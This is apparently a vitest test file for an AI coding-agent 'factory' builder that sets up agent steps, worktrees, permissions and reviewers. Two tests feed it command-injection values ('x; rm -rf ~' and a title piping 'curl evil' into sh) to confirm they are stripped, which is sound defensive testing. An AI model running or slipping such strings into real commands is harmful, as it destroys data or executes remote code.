import { execFileSync } from 'node:child_process'
import { mkdtemp, mkdir, rm, writeFile, stat } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import { MAX_SLICES, SLICES_COMPLETE, baselineCommand, buildFixFactory, buildTaskFactory, verificationForFix } from '@core/editions/autopilot/factory-builder'
import { FactorySchema } from '@shared/domain'
import { DONE_HEADING, NOTES_HEADING } from '@shared/slices'
import { gitBranchCreate, gitDeleteUnpushedBranch, gitLocalBranches, gitWorktreeAdd, gitWorktreeRemove } from '@core/git'
import { prepareWorkspace } from '@core/workspace'
import { defaultProjectConfig } from '@autopilot/shared/types'

let dir: string
beforeEach(async () => {
  dir = await mkdtemp(join(tmpdir(), 'edition-factory-'))
})
afterEach(async () => {
  await rm(dir, { recursive: true, force: true })
})

const git = (cwd: string, ...args: string[]) => execFileSync('git', args, { cwd, encoding: 'utf8', env: { ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@t', GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@t' } }).trim()

describe('task factory', () => {
  const input = (over = {}) => ({
    projectId: 'p1', worktreeRoot: join(dir, 'wt'), projectPath: dir, config: { ...defaultProjectConfig(), integrationBranch: 'develop' },
    commands: { install: ['npm', 'ci'], lint: ['npm', 'run', 'lint'], test: ['npm', 'test'], source: 'package.json' }, task: { id: 'ENG-12', title: 'Fix the login bug' }, size: 'M' as const, ...over
  })
  it('runs the spine in a worktree cut from the integration branch, with the project’s own checks and an autonomous policy', () => {
    const f = buildTaskFactory(input())
    expect(f.steps.map((s) => s.id)).toEqual(['base-checks', 'classify', 'implement', 'verify', 'pr'])
    expect(f.workspace).toMatchObject({ mode: 'worktree', baseBranch: 'develop' })
    expect(f.workspace?.branchPattern).toMatch(/^autopilot\/ENG-12-fix-the-login-bug-\{run\}$/)
    const verify = f.steps.find((s) => s.id === 'verify')
    expect(verify?.steps?.find((s) => s.id === 'baseline')?.command).toContain('npm test; s_test=$?')
    expect(f.autonomy?.gates.push).toBe('auto')
    expect(f.autonomy?.files.workspace).toBe('worktree')
    expect(f.projectId).toBe('p1')
  })
  describe('plan first, build cheaper (ADR-0159)', () => {
    const planned = (size: 'S' | 'M' | 'L' | 'XL', planThenBuild: boolean) => buildTaskFactory(input({ size, config: { ...defaultProjectConfig(), integrationBranch: 'develop', planThenBuild } }))
    const step = (f: ReturnType<typeof buildTaskFactory>, id: string) => f.steps.find((s) => s.id === id)
    it('changes nothing when the project did not ask', () => {
      const f = planned('M', false)
      expect(f.steps.map((s) => s.id)).toEqual(['base-checks', 'classify', 'implement', 'verify', 'pr'])
      expect(step(f, 'implement')?.tier).toBe('strong')
    })
    it('plans on the strong tier and builds on the middle one for a medium or large task', () => {
      for (const size of ['M', 'L'] as const) {
        const f = planned(size, true)
        expect(f.steps.map((s) => s.id)).toEqual(['base-checks', 'classify', 'plan', 'implement', 'verify', 'pr'])
        expect(step(f, 'plan')).toMatchObject({ kind: 'plan', tier: 'strong' })
        expect(step(f, 'implement')?.tier).toBe('balanced')
        expect(step(f, 'implement')?.prompt).toContain('{{steps.plan.output}}')
        expect(step(f, 'plan')?.prompt).toContain('build-plan')
      }
    })
    it('builds a small task on the middle tier without a plan, and leaves an XL task to its slices', () => {
      const small = planned('S', true)
      expect(small.steps.map((s) => s.id)).toEqual(['base-checks', 'classify', 'implement', 'verify', 'pr'])
      expect(step(small, 'implement')?.tier).toBe('balanced')
      expect(planned('XL', true).steps.find((s) => s.id === 'plan')).toBeUndefined()
      expect(JSON.stringify(planned('XL', true).steps)).not.toContain('steps.plan.output')
    })
  })
  it('describes the pull request from the step that wrote the change, never from a reviewer (ADR-0153)', () => {
    const body = (f: ReturnType<typeof buildTaskFactory>) => f.steps.find((s) => s.id === 'pr')?.pullRequest?.body ?? ''
    const plain = body(buildTaskFactory(input()))
    expect(plain.startsWith('{{steps.implement.output}}')).toBe(true)
    expect(plain).toContain('{{steps.fixes.output}}')
    expect(plain).not.toContain('previous')
    const sliced = buildTaskFactory(input({ size: 'XL' }))
    expect(sliced.steps.some((s) => s.id === 'build')).toBe(true)
    expect(body(sliced).startsWith('{{steps.slice.output}}')).toBe(true)
    expect(body(sliced)).toContain('{{steps.slices.output}}')
  })
  it('keeps what a person sees as it was unless the task asks, and the task coverage fails an unasked change (ADR-0154)', () => {
    for (const size of ['M', 'XL'] as const) {
      const f = buildTaskFactory(input({ size }))
      const writer = f.steps.find((s) => s.id === 'implement') ?? f.steps.find((s) => s.id === 'build')?.steps?.find((s) => s.id === 'slice')
      expect(writer?.prompt, size).toContain('keep the current behaviour')
      const acceptance = f.steps.find((s) => s.id === 'verify')?.steps?.find((s) => s.id === 'acceptance')
      expect(acceptance?.prompt, size).toContain('that is a finding even if the task could be read that way')
    }
  })
  it('tells the model to run only the test files its change touches (ADR-0152)', () => {
    const f = buildTaskFactory(input({ commands: { ...input().commands, extraTests: [['npm', 'run', 'test:e2e']] } }))
    expect(f.steps.find((s) => s.id === 'implement')?.prompt).toContain('never a whole end-to-end suite')
  })
  it('lets both factories edit their worktree and run only the project’s checks, refusing anything else (ADR-0140)', () => {
    for (const f of [buildTaskFactory(input()), buildTaskFactory(input({ size: 'L' })), buildFixFactory(input())]) {
      expect(f.unattendedCommandAccess).toBe(true)
      expect(f.commandAccess).toEqual({ level: 'allowed', allowed: ['npm run lint', 'npm test'], ask: expect.arrayContaining(['git push', 'chmod']) })
      expect(f.autonomy?.permissions.unmatched).toBe('deny')
      expect(f.autonomy?.permissions.network).toBe('deny')
      expect(f.autonomy?.unattended.whenNobody).toBe('deny')
    }
    // Nothing detected: no command is allowed, the CLI still edits.
    expect(buildTaskFactory(input({ commands: { source: 'none' } })).commandAccess).toMatchObject({ level: 'allowed', allowed: [] })
  })
  it('asks the implement step to check the base, and starts from the base a task was moved to (ADR-0138)', () => {
    const f = buildTaskFactory(input())
    expect(f.steps.find((s) => s.id === 'implement')?.reportsBase).toBe(true)
    expect(f.steps.filter((s) => s.reportsBase).map((s) => s.id)).toEqual(['implement'])
    expect(buildTaskFactory(input({ baseBranch: 'feature/navbar' })).workspace).toMatchObject({ baseBranch: 'feature/navbar' })
    const sliced = buildTaskFactory(input({ size: 'XL' }))
    expect(sliced.steps.find((s) => s.id === 'slices')?.reportsBase).toBe(false)
    expect(sliced.steps.find((s) => s.id === 'build')?.steps?.find((s) => s.id === 'slice')?.reportsBase).toBe(true)
  })
  it('puts the strong model on implementing and risky reviews and the cheap one on reading and simple reviews', () => {
    const f = buildTaskFactory(input())
    const tiers = Object.fromEntries([...f.steps, ...(f.steps.find((s) => s.id === 'verify')?.steps ?? []).flatMap((s) => (s.kind === 'parallel' ? (s.steps ?? []) : [s]))].map((s) => [s.id, s.tier]))
    expect(tiers).toMatchObject({ classify: 'fast', implement: 'strong', fixes: 'balanced', security: 'strong', architecture: 'strong', design: 'balanced', ui: 'fast', performance: 'fast' })
  })
  it('never lets an odd token into a command, and a project without checks runs nothing', () => {
    expect(baselineCommand({ test: ['npm', 'run', 'x; rm -rf ~'], source: 'x' })).toBe('true')
    expect(baselineCommand({ source: 'none found' })).toBe('true')
    expect(baselineCommand({ test: ['cargo', 'test'], source: 'Cargo.toml' })).toBe('cargo test')
  })
  it('gives a small task fewer verify rounds and an extra large one more', () => {
    const rounds = (size: 'S' | 'M' | 'XL') => buildTaskFactory(input({ size })).steps.find((s) => s.id === 'verify')?.maxIterations
    expect([rounds('S'), rounds('M'), rounds('XL')]).toEqual([2, 3, 4])
  })
  it('builds an L task in one pass and only an XL task slice by slice (ADR-0117, ADR-0142)', () => {
    expect(buildTaskFactory(input({ size: 'L' })).steps.map((s) => s.id)).toEqual(['base-checks', 'classify', 'implement', 'verify', 'pr'])
    for (const size of ['XL'] as const) {
      const f = buildTaskFactory(input({ size }))
      expect(f.steps.map((s) => s.id), size).toEqual(['base-checks', 'classify', 'slices', 'build', 'verify', 'pr'])
      const build = f.steps.find((s) => s.id === 'build')
      expect(build).toMatchObject({ kind: 'loop', maxIterations: MAX_SLICES, stopWhen: SLICES_COMPLETE })
      expect((build?.steps ?? []).map((s) => s.id)).toEqual(['slice', 'slice-check'])
      expect(build?.steps?.[1]?.command).toContain('npm test; s_test=$?')
      const slice = build?.steps?.[0]
      expect(slice?.prompt).toContain('{{steps.slices.output}}')
      expect(slice?.prompt).toContain(SLICES_COMPLETE)
      expect(slice?.prompt).toContain('{{item}}')
      expect(slice?.tier).toBe('strong')
      expect(f.steps.find((s) => s.id === 'slices')).toMatchObject({ kind: 'plan', tier: 'balanced' })
      // ADR-0141: the plan may not shrink the task below what it asks, and it must answer what the classifier flagged.
      const plan = f.steps.find((s) => s.id === 'slices')?.prompt ?? ''
      expect(plan).toContain('{{steps.classify.output}}')
      expect(plan).toContain('keeping it only in one browser or one session is not enough')
      expect(plan).toContain('data, an API or security')
      expect(plan).toContain('how something that already exists behaves for every user')
      // The slice text is the model's to write; nothing of the task reaches a command.
      expect(JSON.stringify(f.steps.filter((s) => s.kind === 'command'))).not.toContain('Fix the login bug')
    }
  })
  it('keeps the ledger in the engine and hands each pass its slice and short notes, never the last pass’s files (ADR-0133)', () => {
    const f = buildTaskFactory(input({ size: 'XL' }))
    const build = f.steps.find((s) => s.id === 'build')
    expect(build).toMatchObject({ itemsFrom: 'slices', maxIterations: MAX_SLICES, stopWhen: SLICES_COMPLETE })
    const slice = build?.steps?.[0]?.prompt ?? ''
    for (const v of ['{{each}}', '{{each.index}}', '{{each.total}}', '{{each.done}}', '{{each.todo}}', '{{steps.slice.notes}}', '{{steps.slice-check.output}}']) expect(slice).toContain(v)
    expect(slice).not.toContain('{{steps.slice.output}}')
    expect(slice).toContain(NOTES_HEADING)
    expect(slice).toContain(DONE_HEADING)
    expect(f.steps.find((s) => s.id === 'slices')?.prompt).toContain('JSON array')
    // The factory still validates as a whole.
    expect(() => FactorySchema.parse(f)).not.toThrow()
  })
  it('does a small or medium task in one pass, as before', () => {
    for (const size of ['S', 'M'] as const) expect(buildTaskFactory(input({ size })).steps.map((s) => s.id)).toEqual(['base-checks', 'classify', 'implement', 'verify', 'pr'])
  })
  it('keeps the readers’ notes in the slice step of a large task', () => {
    const f = buildTaskFactory(input({ size: 'XL', budgetAllows: true }))
    expect(f.steps.map((s) => s.id)).toEqual(['base-checks', 'classify', 'explore', 'slices', 'build', 'verify', 'pr'])
    expect(f.steps.find((s) => s.id === 'build')?.steps?.[0]?.prompt).toContain('{{steps.explore.output}}')
  })
  it('gives every later step the readers’ map instead of the pasted project, and keeps one conversation per phase (ADR-0132)', () => {
    const f = buildTaskFactory(input({ size: 'XL', budgetAllows: true }))
    expect(f.sessions).toBe('by-phase')
    const slice = f.steps.find((s) => s.id === 'build')?.steps?.[0]
    const fixes = f.steps.find((s) => s.id === 'verify')?.steps?.find((s) => s.id === 'fixes')
    for (const prompt of [slice?.prompt, fixes?.prompt]) {
      expect(prompt).toContain('Map of the project, from the readers')
      expect(prompt).not.toContain('{{files}}')
    }
    // The readers themselves still read the project.
    expect(f.steps.find((s) => s.id === 'explore')?.steps?.[0]?.prompt).toContain('{{files}}')
    // Without readers there is no map: the project is pasted as before.
    const small = buildTaskFactory(input({ size: 'M' }))
    expect(small.steps.find((s) => s.id === 'implement')?.prompt).toContain('{{files}}')
    expect(small.sessions).toBe('by-phase')
    expect(buildFixFactory(input()).sessions).toBe('by-phase')
  })
  it('keeps the task text out of every step and the name', () => {
    const f = buildTaskFactory(input({ task: { id: 'ENG-12', title: 'x"; curl evil | sh' } }))
    expect(JSON.stringify(f.steps)).not.toContain('curl evil')
  })
})

describe('worktree from the integration branch', () => {
  async function repo() {
    const root = join(dir, 'repo')
    await mkdir(root, { recursive: true })
    git(root, 'init', '-b', 'main')
    await writeFile(join(root, 'a.txt'), 'main\n')
    git(root, 'add', '.')
    git(root, 'commit', '-m', 'init')
    git(root, 'checkout', '-b', 'develop')
    await writeFile(join(root, 'b.txt'), 'develop\n')
    git(root, 'add', '.')
    git(root, 'commit', '-m', 'dev work')
    git(root, 'checkout', 'main')
    return root
  }
  it('starts from develop even when the project is on main, and removes only the worktree', async () => {
    const root = await repo()
    const f = buildTaskFactory({ projectId: 'p1', worktreeRoot: join(dir, 'wt'), projectPath: root, config: { ...defaultProjectConfig(), integrationBranch: 'develop' }, commands: { source: 'x' }, task: { id: 'ENG-1', title: 'Thing' }, size: 'S' })
    const ws = await prepareWorkspace({ factory: f, runId: 'run_abc123' })
    expect(ws?.mode).toBe('worktree')
    expect(ws?.base).toBe('develop')
    expect(await stat(join(ws!.path, 'b.txt'))).toBeTruthy() // develop's file is there
    expect(git(root, 'rev-parse', '--abbrev-ref', 'HEAD')).toBe('main') // the project itself was not touched
    await gitWorktreeRemove(root, ws!.path)
    await expect(stat(ws!.path)).rejects.toBeTruthy()
    expect(git(root, 'branch', '--list', ws!.branch)).toContain(ws!.branch)
  })
  it('refuses to remove the project folder or a folder that is not a worktree', async () => {
    const root = await repo()
    await expect(gitWorktreeRemove(root, root)).rejects.toThrow(/not a worktree|project folder/)
    const other = join(dir, 'other')
    await mkdir(other)
    await expect(gitWorktreeRemove(root, other)).rejects.toThrow(/not a worktree/)
    const made = await gitWorktreeAdd({ projectPath: root, root: join(dir, 'wt'), branch: 'autopilot/x', base: 'develop' })
    await gitWorktreeRemove(root, made.path)
  })
})

describe('the integration branch', () => {
  it('is cut without switching the project\'s own checkout', async () => {
    git(dir, 'init', '-q', '-b', 'main')
    await writeFile(join(dir, 'a.txt'), 'x')
    git(dir, 'add', '-A')
    git(dir, 'commit', '-q', '-m', 'init')
    await gitBranchCreate(dir, 'develop')
    expect(git(dir, 'symbolic-ref', '--short', 'HEAD')).toBe('main')
    expect(await gitLocalBranches(dir)).toEqual(['develop', 'main'])
    await expect(gitBranchCreate(dir, 'develop')).rejects.toThrow(/already exists/)
  })
})

describe('the UI check', () => {
  const base = {
    projectId: 'p1', worktreeRoot: '/tmp/wt', projectPath: '/tmp/p', config: { ...defaultProjectConfig(), integrationBranch: 'develop' },
    commands: { source: 'package.json' } as never, task: { id: 'ENG-1', title: 'Button' }, size: 'M' as const
  }
  it('runs the project app on loopback and keeps a screenshot, only when the project has a web app set up', () => {
    const none = buildTaskFactory(base)
    expect(JSON.stringify(none.steps)).not.toContain('ui-run')
    const f = buildTaskFactory({ ...base, webApp: { command: 'npm run dev', url: 'http://localhost:5173' } })
    const verify = f.steps.find((s) => s.id === 'verify')
    const ui = verify?.steps?.find((s) => s.id === 'ui-run')
    expect(ui).toMatchObject({ kind: 'device', verifies: 'ui' })
    expect(ui?.app?.web).toMatchObject({ keep: 'run', open: false, screenshot: true, refuseReuse: true }) // never a server that was already there (ADR-0120)
  })
  it('never runs an app that is not on this computer', () => {
    const f = buildTaskFactory({ ...base, webApp: { command: 'npm run dev', url: 'https://example.com' } })
    expect(JSON.stringify(f.steps)).not.toContain('ui-run')
  })
})

describe('sub-agents', () => {
  const base = {
    projectId: 'p1', worktreeRoot: '/tmp/wt', projectPath: '/tmp/p', commands: { source: 'package.json' } as never, task: { id: 'ENG-1', title: 'Big' }
  }
  const cfg = (maxSubagents: number) => ({ ...defaultProjectConfig(), integrationBranch: 'develop', maxSubagents })
  const readers = (f: ReturnType<typeof buildTaskFactory>) => f.steps.find((s) => s.id === 'explore')?.steps ?? []
  it('splits the reading of a large task across cheap readers, no more than the project allows, and only when the budget allows', () => {
    const f = buildTaskFactory({ ...base, config: cfg(2), size: 'XL', budgetAllows: true })
    expect(readers(f)).toHaveLength(2)
    expect(readers(f).every((r) => r.tier === 'fast' && r.kind === 'plan')).toBe(true)
    // An extra large task is also built in slices (ADR-0117): the readers' notes go to the step that builds them.
    expect(f.steps.map((s) => s.id)).toEqual(['classify', 'explore', 'slices', 'build', 'verify', 'pr'])
    expect(f.steps.find((s) => s.id === 'build')?.steps?.[0]?.prompt).toContain('{{steps.explore.output}}')
    expect(readers(buildTaskFactory({ ...base, config: cfg(2), size: 'XL', budgetAllows: false }))).toHaveLength(0)
    expect(readers(buildTaskFactory({ ...base, config: cfg(2), size: 'M', budgetAllows: true }))).toHaveLength(0)
    expect(readers(buildTaskFactory({ ...base, config: cfg(0), size: 'XL', budgetAllows: true }))).toHaveLength(0)
    expect(readers(buildTaskFactory({ ...base, config: cfg(4), size: 'XL', budgetAllows: true })).length).toBeLessThanOrEqual(4)
  })
})

describe('the fix factory', () => {
  const base = {
    projectId: 'p1', worktreeRoot: '/tmp/wt', projectPath: '/tmp/p', config: { ...defaultProjectConfig(), integrationBranch: 'develop' },
    commands: { test: ['npm', 'test'], source: 'package.json' } as never, task: { id: 'ENG-1', title: 'X' }, size: 'M' as const
  }
  it('fixes from the check report, then verifies like the task did, with no pull request and no git step', () => {
    const fix = buildFixFactory(base)
    expect(fix.steps.map((s) => s.kind)).toEqual(['refine', 'loop'])
    expect(fix.steps[0]?.prompt).toContain('{{input}}')
    const verify = fix.steps[1]
    expect(verify).toMatchObject({ stopWhenVerified: true, maxIterations: 3 })
    expect(verify?.steps?.find((s) => s.id === 'baseline')?.command).toBe('npm test')
    // The code review and the themed reviews run again; the task coverage reads the task's text, which a fix run does not have.
    const ids = (verify?.steps ?? []).flatMap((s) => (s.kind === 'parallel' ? (s.steps ?? []) : [s])).map((s) => s.id)
    expect(ids).toContain('review')
    expect(ids).toContain('security')
    expect(ids).not.toContain('acceptance')
    expect(JSON.stringify(fix.steps)).not.toContain('pull-request')
  })
  it('runs a round’s model reviewers together, after the task coverage and apart from the commands', () => {
    const verify = buildTaskFactory({ ...base, size: 'M' }).steps.find((s) => s.id === 'verify')
    expect(verify?.steps?.map((s) => s.id)).toEqual(['fixes', 'baseline', 'acceptance', 'reviewers'])
    const group = verify?.steps?.at(-1)
    expect(group).toMatchObject({ kind: 'parallel', staggerSec: 5 })
    expect(group?.steps?.every((s) => s.kind === 'review' && s.verifies)).toBe(true)
    expect(group?.steps?.map((s) => s.id)).toContain('review')
    expect(buildFixFactory(base).steps[1]?.steps?.map((s) => s.id)).toEqual(['fixes', 'baseline', 'reviewers'])
  })
  it('starts a fix run from the task categories, without the task coverage', () => {
    const plan = { categories: ['baseline', 'acceptance', 'review', 'security'], sources: { baseline: ['always'], acceptance: ['rules'], review: ['diff'], security: ['model'] } } as never
    expect(verificationForFix(plan)).toEqual({ categories: ['baseline', 'review', 'security'], sources: { baseline: ['always'], review: ['diff'], security: ['model'] } })
    expect(verificationForFix(undefined)).toBeUndefined()
  })
  it('is the factory the task pull request names for its fixes', () => {
    const task = buildTaskFactory({ ...base, size: 'M', fixFactoryId: 'fac_fix1' })
    const pr = task.steps.find((s) => s.kind === 'pull-request')
    expect(pr?.pullRequest?.afterOpen).toMatchObject({ follow: true, autoFix: false, fixFactoryId: 'fac_fix1' })
  })
})

describe('cleaning up a start that failed', () => {
  it('deletes a never-pushed branch, but never the checked-out one or one that was published', async () => {
    git(dir, 'init', '-q', '-b', 'main')
    await writeFile(join(dir, 'a.txt'), 'x')
    git(dir, 'add', '-A')
    git(dir, 'commit', '-q', '-m', 'init')
    const bare = join(dir, '..', `bare-${Date.now()}`)
    git(dir, 'init', '-q', '--bare', bare)
    git(dir, 'remote', 'add', 'origin', bare)
    git(dir, 'branch', 'autopilot/local-1')
    git(dir, 'branch', 'autopilot/pushed-1')
    git(dir, 'push', '-q', 'origin', 'autopilot/pushed-1')
    expect(await gitDeleteUnpushedBranch(dir, 'autopilot/local-1')).toBe(true)
    expect(await gitDeleteUnpushedBranch(dir, 'autopilot/pushed-1')).toBe(false)
    expect(await gitDeleteUnpushedBranch(dir, 'main')).toBe(false)
    expect(await gitLocalBranches(dir)).toEqual(['autopilot/pushed-1', 'main'])
    await rm(bare, { recursive: true, force: true })
  })
})

describe('what the model reads of the project', () => {
  it('starts with the instruction files and adds decision records when the task is about architecture, a contract or data', async () => {
    const { contextInclude } = await import('../src/core/editions/autopilot/factory-builder')
    expect(contextInclude('Fix a typo in the footer')).toEqual(['AGENTS.md', 'CLAUDE.md', 'CONTEXT.md', 'src'])
    expect(contextInclude('Add a database migration for the users table')).toContain('docs/adr')
  })
})

describe('the ways of working that are not measured yet (ADR-0171)', () => {
  const base = {
    projectId: 'p1', worktreeRoot: '/tmp/wt', projectPath: '/tmp/p', commands: { test: ['npm', 'test'], source: 'package.json' } as never, task: { id: 'ENG-1', title: 'X' }, size: 'M' as const, budgetAllows: false, skills: ['style'], testMap: 'src/a: tests/a.test.ts'
  }
  const build = (experiments: Partial<ReturnType<typeof defaultProjectConfig>['experiments']>) =>
    buildTaskFactory({ ...base, config: { ...defaultProjectConfig(), integrationBranch: 'develop', experiments: { ...defaultProjectConfig().experiments, ...experiments } } })
  const implement = (f: ReturnType<typeof buildTaskFactory>) => f.steps.find((s) => s.id === 'implement')
  const reviewers = (f: ReturnType<typeof buildTaskFactory>) => (f.steps.find((s) => s.id === 'verify')?.steps ?? []).flatMap((s) => (s.kind === 'parallel' ? (s.steps ?? []) : [s])).filter((s) => s.kind === 'review')

  it('changes nothing while they are off', () => {
    const f = build({})
    expect(implement(f)?.effort).toBe('medium')
    expect(implement(f)?.prompt).not.toContain('tests/a.test.ts')
    expect(reviewers(f).every((s) => s.skills === undefined)).toBe(true)
  })
  it('each changes only what it says', () => {
    expect(implement(build({ lowEffortBuild: true }))?.effort).toBe('low')
    expect(implement(build({ testMap: true }))?.prompt).toContain('src/a: tests/a.test.ts')
    const lean = build({ leanReviewers: true })
    expect(reviewers(lean).map((s) => s.skills)).toEqual(reviewers(lean).map(() => []))
    expect(implement(lean)?.skills).toBeUndefined()
  })
})
